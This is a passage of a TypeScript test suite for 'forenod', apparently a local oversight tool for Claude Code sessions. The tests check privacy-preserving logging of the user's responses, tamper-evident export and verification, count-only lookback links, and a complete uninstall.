      from = beats().length,
      now = () =>
        beats()
          .slice(from)
          .map((x) => x.k);
    await fire('UserPromptSubmit', null, null, { session: s, more: { prompt: 'x' } });
    for (const text of ['1', '2', '3']) await agentWrites(s, `o${text}`, text);
    await fire('Stop', null, null, { session: s });
    expect(now()).toEqual(['said', 'wrote', 'done']);
    saved('mine', 30);
    offset = 40_000;
    await agentWrites(s, 'o4', '4');
    expect(now().slice(3)).toEqual(['hand', 'wrote']);
    await fire('SessionEnd', null, null, { session: s });
    expect(now().slice(5)).toEqual(['end']);
    // of the files there is what they were, and no name of any
    expect(handsIn(s).filter((l) => l.k === 'wrote')).toHaveLength(4);
    const kept = readdirSync(at.hands()).map((f) => readFileSync(join(at.hands(), f), 'utf8'));
    for (const secret of [file, 'rhythm.ts', proj, 'mine']) expect(kept.join('')).not.toContain(secret);
  });
  test('a question refused is a no and not a stop as well, and the agent waits from then on', async () => {
    const from = beats().length;
    await whole('npm install leftish', { session: sid(), answer: 'no' });
    expect(
      beats()
        .slice(from)
        .map((x) => x.k),
    ).toEqual(['no', 'done']);
    const s = sid();
    await fire('Interrupt', null, null, { session: s, more: { reason: 'user' } });
    expect(beats().at(-1)!.k).toBe('stop');
  });
  test('where nothing can be noted, an answer of theirs is written down all the same', async () => {
    const was = readFileSync(rhythmFile(), 'utf8');
    rmSync(rhythmFile());
    mkdirSync(rhythmFile()); // nobody can add a line to a folder
    try {
      const before = (await decisions()).length;
      await whole('npm install rightish', { session: sid(), answer: 'yes' });
      await sync();
      const after = await decisions();
      expect(after).toHaveLength(before + 1);
      expect(after.at(-1)!.outcome).toBe('approved');
    } finally {
      rmSync(rhythmFile(), { recursive: true });
      writeFileSync(rhythmFile(), was, { mode: 0o600 });
    }
  });
  test('it is shown to them, stopped and deleted', async () => {
    const r = await run('rhythm');
    expect(r.text).toMatch(/too few to say: \d+ of 20/);
    expect(r.text).toMatch(/You changed by hand\s+2 of them/);
    // changed while it is off: nobody's to note, also not once it is on again
    const s = sid();
    await agentWrites(s, 'f1', 'on');
    expect((await run('rhythm', 'off')).code).toBe(0);
    expect(existsSync(at.hands())).toBe(false);
    const before = beats().length;
    await fire('UserPromptSubmit', null, null, { session: sid(), more: { prompt: 'x' } });
    saved('off', 30);
    await run('rhythm', 'on');
    offset = 40_000;
    await fire('Stop', null, null, { session: s });
    expect(
      beats()
        .slice(before)
        .map((x) => x.k),
    ).toEqual(['done']);
    await agentWrites(s, 'f2', 'on');
    await run('rhythm', 'forget');
    expect(existsSync(rhythmFile()) || existsSync(at.hands())).toBe(false);
  });
  test('what it says is what was counted', async () => {
    const t0 = Date.UTC(2026, 11, 1, 9),
      one = (k: string, t: number, s: string, w?: number) =>
        JSON.stringify({ t: t0 + t * 1000, k, s, ...(w === undefined ? {} : { w: w * 1000 }) });
    // a hundred windows: in twenty they wrote again after half a minute, the others they closed after five seconds
    const all = Array.from({ length: 100 }, (_, i) => {
      const s = `w${i}`,
        t = i * 1000;
      return [
        one('said', t, s),
        one(i % 10 ? 'yes' : 'left', t + 8, s, 8),
        one('done', t + 10, s),
        ...(i < 20 ? [one('said', t + 40, s), one('stop', t + 50, s)] : []),
        one('end', t + (i < 20 ? 55 : 15), s),
      ];
    }).flat();
    writeFileSync(rhythmFile(), all.join('\n') + '\n', { mode: 0o600 });
    const { text } = await run('rhythm');
    expect(text).toMatch(/You answer it\s+90 of 100 times, half of those within 8 s, nine in ten within 8 s/);
    expect(text).toMatch(
      /You write to it again\s+20 of the 120 times it was done, half of those within 30 s/,
    );
    expect(text).toMatch(/You stopped it\s+20 of 120 times it worked/);
    // where the agent says nothing of a message, as Codex does, only what is known is said
    writeFileSync(
      rhythmFile(),
      Array.from({ length: 3 }, (_, i) => one('stop', i * 60, 'c')).join('\n') + '\n',
    );
    const codex = (await run('rhythm')).text;
    expect(codex).toMatch(/You stopped it\s+3 times/);
    expect(codex).not.toContain('messages of yours');
    await run('rhythm', 'forget');
    expect((await run('rhythm', 'off')).code).toBe(0);
  });
});

describe('every day', () => {
  test('status, grants, statusline and watch', async () => {
    const r = await run('status');
    expect(r.code).toBe(0);
    expect(r.text).toContain('Claude Code');
    expect((await run('grants')).text).toContain('Nothing is handed over');
    const l = spawnSync(process.execPath, [main, 'statusline'], {
      input: '{"session_id":"x"}',
      encoding: 'utf8',
      env: process.env,
    });
    expect(l.stdout).toMatch(/^forenod · shadow day 1 · \d+ sealed/);
    expect(l.status).toBe(0);
    expect((await run('lang', 'tr')).text).toContain('Türkçe');
    expect((await run('status')).text).toContain('gölge modu');
    await run('lang', 'en');
  });
  test('the record comes out whole and checks itself', async () => {
    const p = join(root, 'out.jsonl');
    const r = await run('export', p);
    expect(r.text).toContain('Everything in this file holds together');
    expect(r.code).toBe(0);
    const bad = readFileSync(p, 'utf8').replace('"approved"', '"rejected"');
    writeFileSync(p, bad);
    expect((await run('verify', p)).code).toBe(2);
  });
  test('the doctor finds what is wrong', async () => {
    const r = await run('doctor');
    expect(r.text).toContain('Claude Code');
    expect(r.text).toMatch(/A hook takes \d+ ms/);
  }, 60_000);
  test('looking back counts, and keeps nothing', () => {
    const d = join(homeDir, '.claude/projects/p');
    mkdirSync(d, { recursive: true });
    const t = new Date().toISOString();
    writeFileSync(
      join(d, 'x.jsonl'),
      [
        {
          permissionMode: 'auto',
          timestamp: t,
          cwd: proj,
          message: {
            content: [
              { type: 'tool_use', id: 't1', name: 'Bash', input: { command: 'npm test' } },
              { type: 'tool_use', id: 't2', name: 'Bash', input: { command: 'rm -rf dist' } },
              { type: 'tool_use', id: 't3', name: 'AskUserQuestion', input: { questions: [] } },
            ],
          },
        },
        {
          timestamp: t,
          cwd: proj,
          message: { content: [{ type: 'tool_result', tool_use_id: 't3' }] },
          permissionDecision: { source: 'user_temporary' },
        },
        {
          timestamp: t,
          cwd: proj,
          message: { content: [{ type: 'tool_result', tool_use_id: 't2', is_error: true }] },
          toolDenialKind: 'user-rejected',
        },
      ]
        .map((x) => JSON.stringify(x))
        .join('\n'),
    );
    const before = waitingFiles().length;
    const r = look();
    // "which colour do you want?" is a question too, but it asks no permission
    expect(r).toMatchObject({ calls: 2, asked: 1, no: 1, sessions: 1, at: [1] });
    expect(pictured(r)).toMatchObject({ calls: 2, asked: 1, no: 1, days: 1, never: 1, auto: true });
    expect(waitingFiles().length).toBe(before);
  });
  test('the picture is drawn from an address that holds only counts', async () => {
    const r = await run('lookback', '--link', '--server', 'http://localhost:4747/');
    expect(r.code).toBe(0);
    expect(r.text).toContain('It asked you once. You said no 1 time.');
    const url = r.text.split('\n').find((l) => l.startsWith('http'))!;
    expect(url).toMatch(/^http:\/\/localhost:4747\/lookback#calls=2&asked=1&no=1&[\w=&:,.]+$/);
    expect(url).not.toMatch(/rm|dist|npm|proj/);
  });
  test('unknown words and help', async () => {
    expect((await run('dance')).code).toBe(1);
    expect((await run()).text).toContain('forenod rehearse');
    expect((await run('--version')).text.trim()).toBe('0.1.0');
  });
  test('uninstall leaves nothing behind', async () => {
    // with the times of their work as well
    await run('rhythm', 'on');
    const s = sid();
    write644(join(proj, 'src/last.ts'), 'a');
    for (const ev of ['PreToolUse', 'PostToolUse'])
      await fire(
        ev,
        'Write',
        { file_path: join(proj, 'src/last.ts'), content: 'a' },
        { session: s, id: 'z1' },
      );
    expect(existsSync(rhythmFile()) && existsSync(at.hands())).toBe(true);
    const p = join(homeDir, '.claude/settings.json');
    expect(readFileSync(p, 'utf8')).toContain('hook claude');
    await run('lang', 'tr');
    const r = await run('uninstall', '--yes');
    expect(r.code).toBe(0);
    expect(r.text).toContain('Bu bilgisayardan silindi'); // the last line too, when the settings are already gone
    expect(existsSync(p) ? readFileSync(p, 'utf8') : '').not.toContain('hook claude');
    expect(existsSync(process.env.FORENOD_HOME!)).toBe(false);
    expect((await w.req('/connections', { cookie })).status).toBe(200);
  });
});
void round;
